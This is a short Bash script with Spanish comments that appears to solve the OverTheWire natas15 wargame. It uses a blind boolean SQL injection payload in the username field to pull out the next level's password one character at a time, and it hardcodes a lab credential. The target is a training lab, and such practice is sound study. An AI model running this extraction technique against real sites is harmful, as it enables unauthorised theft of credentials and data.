#!/bin/bash

# Define la URL, el usuario y la contraseña
url="http://natas15.natas.labs.overthewire.org/index.php"
user="natas15"
password="SdqIqBsFcz3yotlNYErZSZwblkm0lrvx"

# Definir el conjunto de caracteres (a-z, A-Z, 0-9)
charset="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789"

# Variable para almacenar la password que estamos construyendo
found_password=""

# Iterar a través de los caracteres y tratar de encontrar la password
while true; do
  found_char=""

  # Probar cada carácter en el charset
  for char in $(echo $charset | fold -w1); do
    # Construir el valor de 'username' con la consulta SQL
    current_username="natas16\" and password like binary \"$found_password$char%\"; -- -"

    echo "Probando password: $found_password$char"

    # Realizar el POST y guardar la respuesta
    response=$(curl -s -X POST -u "$user:$password" \
                       -H "Content-Type: application/x-www-form-urlencoded" \
                       --data-urlencode "username=$current_username" \
                       "$url")

    # Verificar si la respuesta contiene "This user exists."
    if echo "$response" | grep -q "This user exists."; then
      # Concatenar el carácter encontrado a la variable found_password
      found_password="$found_password$char"
      echo "Password válida hasta ahora: $found_password"
      found_char=$char
      break
    fi
  done

  # Si no se encontró un carácter válido, significa que hemos terminado
  if [ -z "$found_char" ]; then
    echo "No se encontraron más caracteres. Password completa: $found_password"
    break
  fi
done
